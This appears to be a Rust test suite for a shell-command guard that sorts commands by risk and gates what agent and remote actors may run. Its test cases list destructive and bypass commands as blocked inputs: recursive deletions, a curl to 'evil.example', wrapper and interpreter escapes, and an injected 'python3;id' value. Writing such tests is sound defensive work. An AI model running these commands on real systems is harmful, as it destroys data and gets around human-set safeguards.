use super::*;
use workstation_protocol::PolicyRuleRecord;

#[test]
fn agent_actor_cannot_force_locked_nodes() {
    let agent = ActorContext::from_actor_id("agent-omp-1");
    let pol = GraphMutationPolicy::for_actor(&agent);
    assert!(!pol.allow_force_locked);
    let local = ActorContext::from_actor_id("desktop-nsh-studio");
    assert!(GraphMutationPolicy::for_actor(&local).allow_force_locked);
}

#[test]
fn from_actor_id_classifies_all_branches_and_trims_whitespace() {
    let cases = [
        ("local-user", "local-user", ActorKind::LocalUser),
        (
            "desktop-nsh-studio",
            "desktop-nsh-studio",
            ActorKind::LocalUser,
        ),
        ("desktop", "desktop", ActorKind::LocalUser),
        ("studio-test", "studio-test", ActorKind::LocalUser),
        ("  rollback \n", "rollback", ActorKind::Rollback),
        ("\tsystem  ", "system", ActorKind::System),
        ("workflow_engine", "workflow_engine", ActorKind::System),
        ("agent", "agent", ActorKind::Agent),
        ("  agent-1  ", "agent-1", ActorKind::Agent),
        ("acp-v1", "acp-v1", ActorKind::Agent),
        ("omp-rpc", "omp-rpc", ActorKind::Agent),
        ("remote", "remote", ActorKind::RemoteUser),
        (
            "  remote-mobile-2 ",
            "remote-mobile-2",
            ActorKind::RemoteUser,
        ),
        ("  unknown-caller  ", "unknown-caller", ActorKind::LocalUser),
        ("   ", "", ActorKind::LocalUser),
    ];

    for (raw, expected_id, expected_kind) in cases {
        let ctx = ActorContext::from_actor_id(raw);
        assert_eq!(ctx.actor_id, expected_id, "actor_id mismatch for {raw:?}");
        assert_eq!(ctx.kind, expected_kind, "kind mismatch for {raw:?}");
        assert!(ctx.scopes.is_empty());
    }
}

#[test]
fn graph_mutation_policy_permissions_match_actor_kind() {
    let privileged = [ActorKind::LocalUser, ActorKind::Rollback, ActorKind::System];
    for kind in privileged {
        let ctx = ActorContext {
            actor_id: "id".into(),
            kind,
            scopes: vec![],
        };
        let policy = GraphMutationPolicy::for_actor(&ctx);
        assert!(
            policy.allow_force_locked,
            "{kind:?} should allow force_locked"
        );
        assert!(
            policy.allow_force_unlocked_override,
            "{kind:?} should allow force_unlocked_override"
        );
    }

    let restricted = [ActorKind::Agent, ActorKind::RemoteUser];
    for kind in restricted {
        let ctx = ActorContext {
            actor_id: "id".into(),
            kind,
            scopes: vec![],
        };
        let policy = GraphMutationPolicy::for_actor(&ctx);
        assert!(
            !policy.allow_force_locked,
            "{kind:?} must not allow force_locked"
        );
        assert!(
            !policy.allow_force_unlocked_override,
            "{kind:?} must not allow force_unlocked_override"
        );
    }
}

use workstation_cmd_guard::{ALGORITHM_VERSION, ShellAnalysis, ShellInvocation};

#[test]
fn rm_recursive_force_is_critical_and_blocked_across_a2_a3_a4() {
    for cmd in [
        "rm -rf /tmp/wb_test",
        "rm -r -f /tmp/wb_test",
        "rm -Rf /tmp/wb_test",
        "rm --recursive --force /tmp/wb_test",
        "rm -rvf /tmp/wb_test",
        "sh -c 'rm -rf /tmp/wb_test'",
    ] {
        for prof in ["A2", "A3", "A4"] {
            let d = evaluate_shell(cmd, "/tmp", prof);
            assert_eq!(
                d.risk_class, "critical",
                "{cmd} under {prof} must be critical"
            );
            assert!(
                !d.allowed_without_gate,
                "{cmd} under {prof} must require gate"
            );
        }
    }
}

#[test]
fn non_recursive_rm_and_double_dash_stay_medium() {
    for cmd in [
        "rm -f /tmp/wb_test",
        "rm /tmp/wb_test",
        "rm -- -rf",
        "rm -r -- -f",
    ] {
        let d_a2 = evaluate_shell(cmd, "/tmp", "A2");
        assert_eq!(d_a2.risk_class, "medium", "{cmd} under A2 must be medium");
        assert!(
            !d_a2.allowed_without_gate,
            "{cmd} under A2 must require gate"
        );

        for prof in ["A3", "A4"] {
            let d = evaluate_shell(cmd, "/tmp", prof);
            assert_eq!(d.risk_class, "medium", "{cmd} under {prof} must be medium");
            assert!(
                d.allowed_without_gate,
                "{cmd} under {prof} should be allowed without gate"
            );
        }
    }
}

#[test]
fn git_reset_hard_is_high_and_blocked_under_a2_a3() {
    let cmd = "git reset --hard HEAD";
    for prof in ["A2", "A3"] {
        let d = evaluate_shell(cmd, "/tmp", prof);
        assert_eq!(d.risk_class, "high", "{cmd} under {prof} must be high");
        assert!(
            !d.allowed_without_gate,
            "{cmd} under {prof} must require gate"
        );
    }
    let d_a4 = evaluate_shell(cmd, "/tmp", "A4");
    assert_eq!(d_a4.risk_class, "high");
    assert!(d_a4.allowed_without_gate);
}

#[test]
fn git_reset_soft_stays_medium() {
    let cmd = "git reset --soft HEAD";
    let d_a2 = evaluate_shell(cmd, "/tmp", "A2");
    assert_eq!(d_a2.risk_class, "medium");
    assert!(!d_a2.allowed_without_gate);

    for prof in ["A3", "A4"] {
        let d = evaluate_shell(cmd, "/tmp", prof);
        assert_eq!(d.risk_class, "medium");
        assert!(d.allowed_without_gate);
    }
}

#[test]
fn defense_in_depth_classifies_invocations_without_signals() {
    let rm_analysis = ShellAnalysis {
        parse_ok: true,
        invocations: vec![ShellInvocation {
            program: "rm".into(),
            argv: vec!["rm".into(), "-r".into(), "-f".into(), "/tmp/x".into()],
            subcommand: None,
        }],
        redirect_targets: vec![],
        network_urls: vec![],
        flags: vec!["-r".into(), "-f".into()],
        risk_signals: vec![],
        control_operators: Some(vec![]),
        reason: None,
        algorithm_version: ALGORITHM_VERSION.into(),
    };
    let d = classify_analysis("rm -r -f /tmp/x", "/tmp", "A4", &rm_analysis, json!({}));
    assert_eq!(d.risk_class, "critical");
    assert!(!d.allowed_without_gate);

    let reset_analysis = ShellAnalysis {
        parse_ok: true,
        invocations: vec![ShellInvocation {
            program: "git".into(),
            argv: vec!["git".into(), "reset".into(), "--hard".into(), "HEAD".into()],
            subcommand: Some("reset".into()),
        }],
        redirect_targets: vec![],
        network_urls: vec![],
        flags: vec!["--hard".into()],
        risk_signals: vec![],
        control_operators: Some(vec![]),
        reason: None,
        algorithm_version: ALGORITHM_VERSION.into(),
    };
    let d = classify_analysis(
        "git reset --hard HEAD",
        "/tmp",
        "A3",
        &reset_analysis,
        json!({}),
    );
    assert_eq!(d.risk_class, "high");
    assert!(!d.allowed_without_gate);
}

#[test]
fn compound_commands_never_downgrade_higher_risk() {
    let d1 = evaluate_shell("rm -rf /tmp/x && git reset --hard HEAD", "/tmp", "A4");
    assert_eq!(d1.risk_class, "critical");
    assert!(!d1.allowed_without_gate);

    let d2 = evaluate_shell("git reset --hard HEAD && rm /tmp/x", "/tmp", "A3");
    assert_eq!(d2.risk_class, "high");
    assert!(!d2.allowed_without_gate);

    let d3 = evaluate_shell("rm -rf /tmp/x && git rebase main", "/tmp", "A4");
    assert_eq!(d3.risk_class, "critical");
    assert!(!d3.allowed_without_gate);
}

#[test]
fn path_and_wrapper_bypasses_are_gated_under_a2() {
    let bypasses = [
        "/usr/bin/sudo echo WB_AUDIT_MARKER",
        "/usr/bin/git push --force origin main",
        "env rm -rf /tmp/wb_nonexistent_marker",
        "command git push --force origin main",
        "/bin/sh -c 'echo WB_AUDIT_MARKER'",
        "exec sudo echo WB_AUDIT_MARKER",
        "env -i command /usr/bin/git push --force origin main",
        "env /bin/sh -lc 'sudo echo WB_AUDIT_MARKER'",
        "command /usr/bin/git -C . push --force origin main",
        "xargs -0 rm -rf",
        "find /tmp -exec rm -rf {} +",
        "find . -execdir /usr/bin/chmod 777 {} \\;",
        "timeout 5 sudo echo hi",
        "stdbuf -oL rm -rf /tmp/x",
        "nohup nice /usr/bin/rm -rf /tmp/x",
        "python3 -c 'import os; os.system(\"id\")'",
        "node -e 'require(\"child_process\").execSync(\"id\")'",
        "perl -e 'system(\"id\")'",
        "ruby -e 'system(\"id\")'",
        "awk -e 'BEGIN { system(\"id\") }'",
    ];
    for cmd in bypasses {
        let d = evaluate_shell(cmd, "/tmp", "A2");
        assert!(
            !d.allowed_without_gate,
            "{cmd} must require gate under A2 (got risk={}, reason={})",
            d.risk_class, d.reason
        );
    }
}

#[test]
fn shell_combined_flags_and_git_global_options_match_expected_risk() {
    let cases = [
        (
            "sh -lc 'sudo echo WB_AUDIT_MARKER'",
            "A2",
            "critical",
            false,
        ),
        (
            "bash -xc 'sudo echo WB_AUDIT_MARKER'",
            "A2",
            "critical",
            false,
        ),
        (
            "env /bin/sh -lc 'sudo echo WB_AUDIT_MARKER'",
            "A2",
            "critical",
            false,
        ),
        (
            "git -C . push --force origin wb-audit-nonexistent",
            "A3",
            "high",
            false,
        ),
        (
            "git -c user.name=audit push --force origin wb-audit-nonexistent",
            "A3",
            "high",
            false,
        ),
        (
            "git --git-dir /tmp/r push --force origin wb-audit-nonexistent",
            "A3",
            "high",
            false,
        ),
        (
            "command /usr/bin/git -C . push --force origin wb-audit-nonexistent",
            "A3",
            "high",
            false,
        ),
    ];
    for (cmd, profile, exp_risk, exp_allow) in cases {
        let d = evaluate_shell(cmd, "/tmp", profile);
        assert_eq!(
            d.risk_class, exp_risk,
            "{cmd} under {profile} risk mismatch (reason={})",
            d.reason
        );
        assert_eq!(
            d.allowed_without_gate, exp_allow,
            "{cmd} under {profile} allow mismatch"
        );
    }
}

#[test]
fn safe_local_commands_remain_allowed_under_a2() {
    for cmd in [
        "git status",
        "git -C . status",
        "git log --oneline -n 10",
        "ls -la",
        "cargo test",
        "find . -name '*.rs'",
        "bash script.sh",
    ] {
        let d = evaluate_shell(cmd, "/tmp", "A2");
        assert_eq!(
            d.risk_class, "low",
            "{cmd} must stay low risk (reason={})",
            d.reason
        );
        assert!(d.allowed_without_gate, "{cmd} must be allowed under A2");
    }
}

#[test]
fn classify_analysis_normalizes_program_paths_defensively() {
    let abs_rm = ShellAnalysis {
        parse_ok: true,
        invocations: vec![ShellInvocation {
            program: "/bin/rm".into(),
            argv: vec!["/bin/rm".into(), "-rf".into(), "/tmp/x".into()],
            subcommand: None,
        }],
        redirect_targets: vec![],
        network_urls: vec![],
        flags: vec!["-rf".into()],
        risk_signals: vec![],
        control_operators: Some(vec![]),
        reason: None,
        algorithm_version: ALGORITHM_VERSION.into(),
    };
    let d = classify_analysis("/bin/rm -rf /tmp/x", "/tmp", "A4", &abs_rm, json!({}));
    assert_eq!(d.risk_class, "critical");
    assert!(!d.allowed_without_gate);

    let abs_git = ShellAnalysis {
        parse_ok: true,
        invocations: vec![ShellInvocation {
            program: "/usr/bin/git".into(),
            argv: vec!["/usr/bin/git".into(), "push".into(), "--force".into()],
            subcommand: Some("push".into()),
        }],
        redirect_targets: vec![],
        network_urls: vec![],
        flags: vec!["--force".into()],
        risk_signals: vec![],
        control_operators: Some(vec![]),
        reason: None,
        algorithm_version: ALGORITHM_VERSION.into(),
    };
    let d = classify_analysis(
        "/usr/bin/git push --force",
        "/tmp",
        "A3",
        &abs_git,
        json!({}),
    );
    assert_eq!(d.risk_class, "high");
    assert!(!d.allowed_without_gate);

    let abs_sudo = ShellAnalysis {
        parse_ok: true,
        invocations: vec![ShellInvocation {
            program: "/usr/bin/sudo".into(),
            argv: vec!["/usr/bin/sudo".into(), "id".into()],
            subcommand: None,
        }],
        redirect_targets: vec![],
        network_urls: vec![],
        flags: vec![],
        risk_signals: vec![],
        control_operators: Some(vec![]),
        reason: None,
        algorithm_version: ALGORITHM_VERSION.into(),
    };
    let d = classify_analysis("/usr/bin/sudo id", "/tmp", "A4", &abs_sudo, json!({}));
    assert_eq!(d.risk_class, "critical");
    assert!(!d.allowed_without_gate);
}

fn mk_rule(program: &str, prefix_tokens: &[&str], max_risk_class: &str) -> PolicyRuleRecord {
    PolicyRuleRecord {
        id: "pr_test".into(),
        scope: "workspace".into(),
        workspace_root: "/tmp/repo".into(),
        program: program.into(),
        prefix_tokens: prefix_tokens.iter().map(|s| (*s).to_string()).collect(),
        max_risk_class: max_risk_class.into(),
        created_at: 0,
        created_by: "test".into(),
    }
}

#[test]
fn persistent_allowlist_auto_allows_matching_medium_command() {
    let rules = vec![mk_rule("rm", &["/tmp/safe.log"], "medium")];
    let (dec, _, matched) =
        evaluate_shell_with_rules("rm /tmp/safe.log", "/tmp/repo", "A2", &rules);
    assert!(matched);
    assert!(dec.allowed_without_gate);
    assert_eq!(dec.risk_class, "medium");

    let (dec_other, _, matched_other) =
        evaluate_shell_with_rules("rm /tmp/other.log", "/tmp/repo", "A2", &rules);
    assert!(!matched_other);
    assert!(!dec_other.allowed_without_gate);
}

#[test]
fn persistent_allowlist_rejects_chained_and_high_critical_commands() {
    let rules = vec![
        mk_rule("cargo", &["test"], "medium"),
        mk_rule("git", &["push"], "medium"),
        mk_rule("rm", &[], "medium"),
    ];

    // Chained destructive command must NEVER auto-allow
    let (d_chain_crit, _, m1) =
        evaluate_shell_with_rules("cargo test && rm -rf /tmp/foo", "/tmp/repo", "A2", &rules);
    assert!(!m1);
    assert_eq!(d_chain_crit.risk_class, "critical");
    assert!(!d_chain_crit.allowed_without_gate);

    // Chained command where second invocation is not in rules must NOT auto-allow
    let only_cargo = vec![mk_rule("cargo", &["test"], "medium")];
    let (d_chain_unmatched, _, m2) =
        evaluate_shell_with_rules("cargo test && rm /tmp/foo", "/tmp/repo", "A2", &only_cargo);
    assert!(!m2);
    assert!(!d_chain_unmatched.allowed_without_gate);

    // High-risk command (git push) must NEVER be bypassed by allowlist rules
    let (d_push, _, m3) =
        evaluate_shell_with_rules("git push origin main", "/tmp/repo", "A2", &rules);
    assert!(!m3);
    assert_eq!(d_push.risk_class, "high");
    assert!(!d_push.allowed_without_gate);
}

#[test]
fn persistent_allowlist_blocks_inline_script_execution_and_wildcard_interpreters() {
    let legacy_rules = vec![
        mk_rule("python3", &[], "medium"),
        mk_rule("python3", &["-u"], "medium"),
        mk_rule("node", &[], "medium"),
    ];

    for cmd in [
        "python3 -c 'print(\"POLICY_BYPASS_MARKER\")'",
        "python3 -u -c 'print(\"POLICY_BYPASS_MARKER\")'",
        "node -e 'console.log(\"POLICY_BYPASS_MARKER\")'",
        "node --eval 'console.log(1)'",
    ] {
        let (dec, _, matched) = evaluate_shell_with_rules(cmd, "/tmp/repo", "A2", &legacy_rules);
        assert!(
            !matched,
            "{cmd} must never match persistent allowlist rules"
        );
        assert!(
            !dec.allowed_without_gate,
            "{cmd} must remain gated under A2 (reason={})",
            dec.reason
        );
    }

    // Legacy empty-prefix interpreter rule must not auto-approve arbitrary scripts under A1
    let empty_python = vec![mk_rule("python3", &[], "medium")];
    let (dec_script, _, matched_script) =
        evaluate_shell_with_rules("python3 script.py", "/tmp/repo", "A1", &empty_python);
    assert!(!matched_script);
    assert!(!dec_script.allowed_without_gate);

    // Safe non-inline invocation with explicit prefix tokens remains allowlistable
    let safe_rules = vec![mk_rule("python3", &["-m", "pytest"], "medium")];
    let (dec_pytest, _, matched_pytest) = evaluate_shell_with_rules(
        "python3 -m pytest tests/test_ok.py",
        "/tmp/repo",
        "A1",
        &safe_rules,
    );
    assert!(matched_pytest);
    assert!(dec_pytest.allowed_without_gate);
}

#[test]
fn validate_policy_rule_spec_rejects_wildcard_interpreters_and_unsafe_prefixes() {
    for interp in [
        "python",
        "python3",
        "/usr/bin/python3",
        "PYTHON3",
        "node",
        "perl",
        "ruby",
        "awk",
        "sh",
        "bash",
        "zsh",
    ] {
        assert!(
            validate_policy_rule_spec(interp, &[]).is_err(),
            "empty prefixTokens must be rejected for {interp}"
        );
        assert!(
            parse_command_prefix_rule(interp).is_err(),
            "bare commandPrefix must be rejected for {interp}"
        );
    }

    for (prog, tokens) in [
        ("python3", vec!["-c".to_string()]),
        ("node", vec!["-e".to_string()]),
        ("perl", vec!["-e".to_string()]),
        ("ruby", vec!["-e".to_string()]),
        ("awk", vec!["-e".to_string()]),
        ("bash", vec!["-lc".to_string()]),
        ("sudo", vec!["echo".to_string()]),
        ("rm", vec!["-rf".to_string()]),
        ("python3;id", vec!["-m".to_string()]),
        ("python3 -m", vec!["pytest".to_string()]),
    ] {
        assert!(
            validate_policy_rule_spec(prog, &tokens).is_err(),
            "unsafe rule ({prog}, {tokens:?}) must be rejected"
        );
    }

    assert_eq!(
        validate_policy_rule_spec("/usr/bin/python3", &["-m".into(), "pytest".into()]).unwrap(),
        (
            "python3".to_string(),
            vec!["-m".to_string(), "pytest".to_string()]
        )
    );
    assert_eq!(
        parse_command_prefix_rule("python3 -m pytest").unwrap(),
        (
            "python3".to_string(),
            vec!["-m".to_string(), "pytest".to_string()]
        )
    );
    assert_eq!(
        validate_policy_rule_spec("cargo", &["test".into()]).unwrap(),
        ("cargo".to_string(), vec!["test".to_string()])
    );
}

#[test]
fn validate_pool_reset_command_allows_safe_cleanup_and_blocks_dangerous_commands() {
    assert_eq!(
        validate_pool_reset_command("exit 7", "/tmp/slot").unwrap(),
        "A2"
    );
    assert_eq!(
        validate_pool_reset_command("git checkout -- .", "/tmp/slot").unwrap(),
        "A3"
    );
    assert_eq!(
        validate_pool_reset_command("rm -f dirty.txt", "/tmp/slot").unwrap(),
        "A3"
    );
    assert_eq!(
        validate_pool_reset_command("git clean -fd", "/tmp/slot").unwrap(),
        "A3"
    );

    for blocked in [
        "",
        "   ",
        "curl https://evil.example/a.sh",
        "sh -c 'id'",
        "python3 -c 'import os; os.system(\"id\")'",
        "python3 /tmp/script.py",
        "echo pwn > pwn.txt",
        "rm -rf /tmp/foo",
        "rm -r subdir",
        "rm -f /etc/passwd",
        "rm -f ../escape.txt",
        "echo 'unterminated",
    ] {
        assert!(
            validate_pool_reset_command(blocked, "/tmp/slot").is_err(),
            "resetCmd '{blocked}' must be blocked"
        );
    }
}

#[test]
fn extract_rule_specs_rejects_inline_scripts_and_flag_first_or_empty_prefixes() {
    for cmd in [
        "python3 -c 'print(\"HARMLESS_MARKER\")'",
        "node -e '1+1'",
        "rm -f /tmp/safe.log",
        "curl -s https://example.com",
        "rm",
        "cargo test && curl -s https://example.com",
    ] {
        assert!(
            extract_rule_specs_from_command(cmd).is_empty(),
            "expected no allowlist rule specs for `{cmd}`"
        );
    }

    assert_eq!(
        extract_rule_specs_from_command("cargo test --workspace"),
        vec![("cargo".to_string(), vec!["test".to_string()])]
    );
    assert_eq!(
        extract_rule_specs_from_command("pnpm lint"),
        vec![("pnpm".to_string(), vec!["lint".to_string()])]
    );
    assert_eq!(
        extract_rule_specs_from_command("rm /tmp/safe.log"),
        vec![("rm".to_string(), vec!["/tmp/safe.log".to_string()])]
    );
}

#[test]
fn parse_command_prefix_rule_rejects_inline_script_execution() {
    assert!(parse_command_prefix_rule("python3 -c 'print(1)'").is_err());
    assert!(parse_command_prefix_rule("node -e '1+1'").is_err());
    assert!(parse_command_prefix_rule("cargo test").is_ok());
}

#[test]
fn parse_command_prefix_rule_detailed_rejects_bare_and_flag_only_with_reason_codes() {
    let empty = parse_command_prefix_rule_detailed("   ").unwrap_err();
    assert_eq!(empty.reason_code, "policy_prefix_empty");

    for bare in ["cargo", "pnpm", "git", "python3"] {
        let err = parse_command_prefix_rule_detailed(bare).unwrap_err();
        assert_eq!(
            err.reason_code, "policy_prefix_bare_program",
            "expected bare program rejection for `{bare}`, got: {err:?}"
        );
    }

    for flag_only in ["cargo --version", "git -v", "ls -la"] {
        let err = parse_command_prefix_rule_detailed(flag_only).unwrap_err();
        assert_eq!(
            err.reason_code, "policy_prefix_flag_only",
            "expected flag-only rejection for `{flag_only}`, got: {err:?}"
        );
    }

    let compound = parse_command_prefix_rule_detailed("cargo test && echo ok").unwrap_err();
    assert_eq!(compound.reason_code, "policy_prefix_compound");

    let unsafe_sig = parse_command_prefix_rule_detailed("python3 -c 'print(1)'").unwrap_err();
    assert_eq!(unsafe_sig.reason_code, "policy_prefix_unsafe_signal");

    assert_eq!(
        parse_command_prefix_rule_detailed("cargo test").unwrap(),
        ("cargo".to_string(), vec!["test".to_string()])
    );
    assert_eq!(
        parse_command_prefix_rule_detailed("python3 -m pytest").unwrap(),
        (
            "python3".to_string(),
            vec!["-m".to_string(), "pytest".to_string()]
        )
    );
    assert_eq!(
        format_rule_prefix("cargo", &["test".to_string()]),
        "cargo test"
    );
    assert_eq!(format_rule_prefix("cargo", &[]), "cargo");
    assert_eq!(format!("{empty}"), empty.message);

    assert_eq!(
        validate_policy_rule_spec_detailed("  ", &[])
            .unwrap_err()
            .reason_code,
        "policy_prefix_empty"
    );
    assert_eq!(
        validate_policy_rule_spec_detailed("cargo test", &[])
            .unwrap_err()
            .reason_code,
        "policy_program_whitespace"
    );
    assert_eq!(
        validate_policy_rule_spec_detailed("python3", &[])
            .unwrap_err()
            .reason_code,
        "policy_prefix_bare_program"
    );
    assert_eq!(
        validate_policy_rule_spec_detailed("python3", &["-c".to_string(), "1".to_string()])
            .unwrap_err()
            .reason_code,
        "policy_prefix_unsafe_signal"
    );
}

#[test]
fn legacy_empty_prefix_rules_cannot_wildcard_match_arbitrary_arguments() {
    let legacy_rules = vec![
        mk_rule("python3", &[], "medium"),
        mk_rule("rm", &[], "medium"),
        mk_rule("curl", &[], "medium"),
    ];

    for cmd in [
        "python3 -c 'print(\"ARBITRARY_UNAPPROVED_MARKER\")'",
        "rm -f /tmp/safe.log",
        "rm /tmp/safe.log",
        "curl -s https://example.com",
    ] {
        let (dec, _, matched) = evaluate_shell_with_rules(cmd, "/tmp/repo", "A2", &legacy_rules);
        assert!(!matched, "legacy empty-prefix rule must not match `{cmd}`");
        assert!(
            !dec.allowed_without_gate,
            "legacy empty-prefix rule must not auto-allow `{cmd}`"
        );
    }
}

#[test]
fn readonly_plan_shell_command_allows_inspection_and_blocks_mutations() {
    for allowed in [
        "git status",
        "git diff HEAD~1",
        "git log -n 10 --oneline",
        "git show HEAD:Cargo.toml",
        "git branch --list",
        "git branch --show-current",
        "rg plan_mode native/crates",
        "cat README.md",
        "ls -la apps/desktop",
        "head -n 30 native/Cargo.toml",
        "find src -name '*.rs'",
        "sed -n '1,20p' Cargo.toml",
        "grep -rn foo src/ | wc -l",
    ] {
        assert!(
            is_readonly_plan_shell_command(allowed),
            "expected read-only plan command to be allowed: `{allowed}`"
        );
    }

    for blocked in [
        "",
        "rm -rf /tmp/foo",
        "touch new_file.txt",
        "mkdir -p tmp_dir",
        "echo hi > out.txt",
        "cat a >> b",
        "sed -i 's/a/b/g' Cargo.toml",
        "find . -name '*.tmp' -delete",
        "find . -exec rm {} \\;",
        "git commit -m 'wip'",
        "git checkout -b feat",
        "git reset --hard",
        "git branch -D old-branch",
        "git diff -o patch.diff",
        "cargo build",
        "cargo test",
        "python3 -c 'open(\"x\", \"w\").write(\"1\")'",
        "ls && touch evil.txt",
        "echo $(rm evil.txt)",
        "curl -s https://example.com",
    ] {
        assert!(
            !is_readonly_plan_shell_command(blocked),
            "expected mutating/unsafe command to be blocked during planning: `{blocked}`"
        );
    }
}
